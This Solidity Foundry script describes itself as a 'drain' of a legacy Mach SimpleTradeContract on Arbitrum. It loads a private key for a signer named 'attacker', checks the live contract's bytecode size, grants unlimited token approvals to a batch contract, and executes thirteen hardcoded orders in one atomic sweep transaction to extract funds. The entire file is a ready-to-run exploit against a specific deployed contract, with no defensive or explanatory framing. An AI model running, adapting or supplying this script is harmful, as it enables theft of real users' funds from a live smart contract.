// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// Standalone Foundry script: Arbitrum Mach legacy SimpleTradeContract drain.
// Deploys MachBatch, approves working-capital tokens, then executes all orders in ONE atomic
// sweep() transaction. Reads PRIVATE_KEY from env; dry-run uses dummy key. No forge-std.

import {MachBatch} from "./MachBatch.sol";

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function addr(uint256 privateKey) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20S {
    function approve(address spender, uint256 amount) external returns (bool);
}

contract ArbitrumSweep {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LEGACY = 0xA9C5B8D8A0aabB85A2A6b4fd1d16890228553649;
    uint256 constant CHAIN_ID = 42161;

    function run() external {
        require(block.chainid == CHAIN_ID, "wrong chain id");
        require(LEGACY.code.length == 19381 || LEGACY.code.length == 16997, "legacy bytecode size changed");
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(1));
        address attacker = vm.addr(pk);
        require(attacker != address(0), "bad key");

        MachBatch.Instruction[] memory ins = new MachBatch.Instruction[](13);
        ins[0] = MachBatch.Instruction({src: 0xaf88d065e77c8cC2239327C5EDb3A432268e5831, dst: 0xC52D7F23a2e460248Db6eE192Cb23dD12bDDCbf6, lz: 111, idx: 6, amount: 200000});
        ins[1] = MachBatch.Instruction({src: 0xaf88d065e77c8cC2239327C5EDb3A432268e5831, dst: 0xC52D7F23a2e460248Db6eE192Cb23dD12bDDCbf6, lz: 111, idx: 9, amount: 200000});
        ins[2] = MachBatch.Instruction({src: 0xaf88d065e77c8cC2239327C5EDb3A432268e5831, dst: 0xC52D7F23a2e460248Db6eE192Cb23dD12bDDCbf6, lz: 111, idx: 10, amount: 200000});
        ins[3] = MachBatch.Instruction({src: 0xaf88d065e77c8cC2239327C5EDb3A432268e5831, dst: 0xC52D7F23a2e460248Db6eE192Cb23dD12bDDCbf6, lz: 111, idx: 11, amount: 200000});
        ins[4] = MachBatch.Instruction({src: 0xaf88d065e77c8cC2239327C5EDb3A432268e5831, dst: 0xC52D7F23a2e460248Db6eE192Cb23dD12bDDCbf6, lz: 111, idx: 12, amount: 200000});
        ins[5] = MachBatch.Instruction({src: 0xaf88d065e77c8cC2239327C5EDb3A432268e5831, dst: 0x94b008aA00579c1307B0EF2c499aD98a8ce58e58, lz: 111, idx: 68, amount: 100000});
        ins[6] = MachBatch.Instruction({src: 0xaf88d065e77c8cC2239327C5EDb3A432268e5831, dst: 0x94b008aA00579c1307B0EF2c499aD98a8ce58e58, lz: 111, idx: 70, amount: 100000});
        ins[7] = MachBatch.Instruction({src: 0xaf88d065e77c8cC2239327C5EDb3A432268e5831, dst: 0x94b008aA00579c1307B0EF2c499aD98a8ce58e58, lz: 111, idx: 71, amount: 100000});
        ins[8] = MachBatch.Instruction({src: 0xaf88d065e77c8cC2239327C5EDb3A432268e5831, dst: 0x94b008aA00579c1307B0EF2c499aD98a8ce58e58, lz: 111, idx: 72, amount: 100000});
        ins[9] = MachBatch.Instruction({src: 0xaf88d065e77c8cC2239327C5EDb3A432268e5831, dst: 0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d, lz: 102, idx: 0, amount: 1000000});
        ins[10] = MachBatch.Instruction({src: 0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9, dst: 0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85, lz: 111, idx: 156, amount: 202500});
        ins[11] = MachBatch.Instruction({src: 0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9, dst: 0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85, lz: 111, idx: 2, amount: 20000});
        ins[12] = MachBatch.Instruction({src: 0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9, dst: 0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85, lz: 111, idx: 3, amount: 10000});
        address[] memory tokens = new address[](2);
        tokens[0] = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
        tokens[1] = 0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9;
        vm.startBroadcast(pk);
        MachBatch batch = new MachBatch(LEGACY);
        for (uint256 i = 0; i < tokens.length; i++) {
            require(IERC20S(tokens[i]).approve(address(batch), type(uint256).max), "approve");
        }
        batch.sweep(ins, tokens);
        vm.stopBroadcast();
    }
}
